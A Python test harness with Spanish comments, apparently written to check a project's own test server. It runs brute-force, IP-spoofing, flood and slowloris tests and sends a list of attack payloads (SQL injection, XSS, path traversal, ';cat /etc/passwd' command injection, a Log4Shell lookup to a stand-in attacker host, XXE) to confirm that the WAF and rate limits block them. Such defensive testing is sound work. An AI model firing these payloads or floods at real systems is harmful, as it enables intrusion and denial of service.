"""Ataques masivos simulados contra una instalación de PRUEBA (proxy + API con los límites de producción).

    python infra/pruebas/ataques.py --base https://localhost

Úselo solo contra un servidor de pruebas propio: genera miles de peticiones y bloquea la IP de origen durante
un minuto. Cada escenario imprime lo que pasó y si el resultado es el esperado (OK / FALLA); el código de salida
es 1 si alguno falla. Escenarios:

  1. Fuerza bruta de inicio de sesión: ráfaga de 300 intentos; el proxy debe cortar en el límite por minuto.
  2. Suplantar la IP (X-Forwarded-For / X-Real-IP falsos) no debe saltarse el límite.
  3. Inundación de la API sin sesión (5000 peticiones concurrentes): 401 y luego 429, nunca 5xx.
  4. El servicio sigue sano durante la inundación (/healthz responde).
  5. Cargas maliciosas (SQLi, XSS, recorrido de rutas, inyección de órdenes, Log4Shell, XXE): el WAF responde 403.
  6. Cuerpo gigante (25 MB): 413 sin agotar memoria.
  7. Rutas internas (/api/internal, /metrics) inaccesibles desde fuera: 404.
  8. Conexiones lentas (estilo slowloris): 300 conexiones abiertas a medias no impiden atender a un usuario normal.
Los escenarios que agotan el límite esperan al minuto siguiente antes de continuar.
"""
from __future__ import annotations

import argparse
import asyncio
import ssl
import sys
import time
from collections import Counter
from urllib.parse import urlparse

import httpx

RESULTADOS: list[tuple[str, bool, str]] = []


def anotar(nombre: str, ok: bool, detalle: str):
    RESULTADOS.append((nombre, ok, detalle))
    print(f"[{'OK' if ok else 'FALLA'}] {nombre}: {detalle}", flush=True)


async def rafaga(cli: httpx.AsyncClient, n: int, concurrencia: int, fabrica) -> Counter:
    sem = asyncio.Semaphore(concurrencia)
    codigos: Counter = Counter()

    async def una(i):
        async with sem:
            try:
                r = await fabrica(i)
                codigos[r.status_code] += 1
            except httpx.HTTPError as e:
                codigos[type(e).__name__] += 1

    await asyncio.gather(*(una(i) for i in range(n)))
    return codigos


async def esperar_ventana(msg: str):
    print(f"   … esperando 62 s a que se renueve la ventana del límite ({msg})", flush=True)
    await asyncio.sleep(62)


async def fuerza_bruta(cli, limite_auth: int):
    c = await rafaga(cli, 300, 50, lambda i: cli.post("/api/auth/dev-login", json={"username": f"no.existe.{i}"}))
    aceptadas = sum(v for k, v in c.items() if k != 429)
    anotar("1. Fuerza bruta de login (300 intentos)", c[429] >= 300 - limite_auth - 5 and not any(
        isinstance(k, int) and k >= 500 for k in c), f"códigos {dict(c)}; pasaron al servidor {aceptadas}")
    c2 = await rafaga(cli, 50, 10, lambda i: cli.post("/api/auth/dev-login", json={"username": "x"}, headers={
        "X-Forwarded-For": f"10.9.{i}.1", "X-Real-IP": f"10.8.{i}.1", "Forwarded": f"for=10.7.{i}.1"}))
    anotar("2. Suplantar IP con cabeceras falsas", c2[429] == 50, f"códigos {dict(c2)} (deben seguir bloqueadas)")
    await esperar_ventana("auth")


async def inundacion(cli, base):
    sano: list[int] = []
    parar = asyncio.Event()

    async def vigilar():
        async with httpx.AsyncClient(base_url=base, verify=False, timeout=10) as v:  # nosec B501 - prueba local
            while not parar.is_set():
                try:
                    sano.append((await v.get("/healthz")).status_code)
                except httpx.HTTPError:
                    sano.append(0)
                await asyncio.sleep(0.5)

    tarea = asyncio.create_task(vigilar())
    t0 = time.perf_counter()
    c = await rafaga(cli, 5000, 200, lambda i: cli.get("/api/incidentes/tipos"))
    dur = time.perf_counter() - t0
    parar.set()
    await tarea
    malos = {k: v for k, v in c.items() if not (isinstance(k, int) and k in (401, 429))}
    anotar("3. Inundación sin sesión (5000 peticiones)", not malos and c[429] > 0,
           f"{dur:.1f} s, códigos {dict(c)}")
    anotar("4. /healthz durante la inundación", sano and all(s == 200 for s in sano),
           f"{len(sano)} comprobaciones, códigos {dict(Counter(sano))}")
    await esperar_ventana("api")


CARGAS = [
    ("SQLi en consulta", "GET", "/api/transformadores?q=1' OR '1'='1' --", None),
    ("SQLi UNION", "GET", "/api/transformadores?q=1 UNION SELECT username,password FROM usuario--", None),
    ("XSS en consulta", "GET", "/api/transformadores?q=<script>alert(document.cookie)</script>", None),
    ("XSS en cuerpo", "POST", "/api/incidentes/formulario", '{"descripcion":"<img src=x onerror=alert(1)>"}'),
    ("Recorrido de rutas", "GET", "/api/archivos/..%2f..%2f..%2fetc%2fpasswd", None),
    ("Recorrido Windows", "GET", "/api/archivos?ruta=..\\..\\windows\\win.ini", None),
    ("Inyección de órdenes", "GET", "/api/transformadores?q=;cat /etc/passwd", None),
    ("Inyección PowerShell", "GET", "/api/transformadores?q=|powershell -enc SQBFAFgA", None),
    ("Log4Shell", "GET", "/api/salud?x=${jndi:ldap://atacante.invalid/a}", None),
    ("XXE", "POST", "/api/incidentes/formulario",
     '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>'),
]


async def cargas_maliciosas(cli):
    for nombre, metodo, ruta, cuerpo in CARGAS:
        cab = {"Content-Type": "application/xml" if cuerpo and cuerpo.startswith("<") else "application/json"}
        r = await cli.request(metodo, ruta, content=cuerpo, headers=cab)
        anotar(f"5. WAF · {nombre}", r.status_code == 403, f"{r.status_code}")


async def cuerpo_gigante(cli):
    try:
        r = await cli.post("/api/incidentes/formulario", content=b"a" * (25 * 1024 * 1024),
                           headers={"Content-Type": "application/json"})
        anotar("6. Cuerpo de 25 MB", r.status_code == 413, f"{r.status_code}")
    except httpx.HTTPError as e:  # el proxy puede cortar la conexión al pasar el límite: también es correcto
        anotar("6. Cuerpo de 25 MB", True, f"conexión cortada por el proxy ({type(e).__name__})")


async def internas(cli):
    for ruta in ("/api/internal/lector/mensajes", "/metrics", "/api/internal/../internal/x"):
        r = await cli.get(ruta)
        anotar(f"7. Ruta interna {ruta}", r.status_code in (403, 404), f"{r.status_code}")


async def lentas(base):
    u = urlparse(base)
    puerto = u.port or 443
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE  # nosec B501 - prueba local con certificado autofirmado
    abiertas = []
    for _ in range(300):
        try:
            _, w = await asyncio.wait_for(asyncio.open_connection(u.hostname, puerto, ssl=ctx), 5)
            w.write(b"GET /api/salud HTTP/1.1\r\nHost: " + u.hostname.encode() + b"\r\nX-a: ")
            abiertas.append(w)
        except (OSError, TimeoutError):
            break
    await asyncio.sleep(3)
    async with httpx.AsyncClient(base_url=base, verify=False, timeout=10) as cli:  # nosec B501 - prueba local
        t0 = time.perf_counter()
        r = await cli.get("/healthz")
        dur = (time.perf_counter() - t0) * 1000
    anotar("8. Usuario normal con 300 conexiones lentas abiertas", r.status_code == 200 and dur < 2000,
           f"{len(abiertas)} conexiones lentas; respuesta {r.status_code} en {dur:.0f} ms")
    for w in abiertas:
        w.close()


async def principal(base: str, limite_auth: int):
    async with httpx.AsyncClient(base_url=base, verify=False, timeout=30,  # nosec B501 - prueba local
                                 limits=httpx.Limits(max_connections=200)) as cli:
        await cargas_maliciosas(cli)
        await cuerpo_gigante(cli)
        await internas(cli)
        await lentas(base)
        await fuerza_bruta(cli, limite_auth)
        await inundacion(cli, base)
    fallas = [r for r in RESULTADOS if not r[1]]
    print(f"\n{len(RESULTADOS) - len(fallas)}/{len(RESULTADOS)} escenarios con el resultado esperado")
    return 1 if fallas else 0


def main():
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--base", default="https://localhost")
    p.add_argument("--limite-auth", type=int, default=60, help="GT_LIMITE_AUTH_MIN configurado en el proxy")
    a = p.parse_args()
    sys.exit(asyncio.run(principal(a.base, a.limite_auth)))


if __name__ == "__main__":
    main()
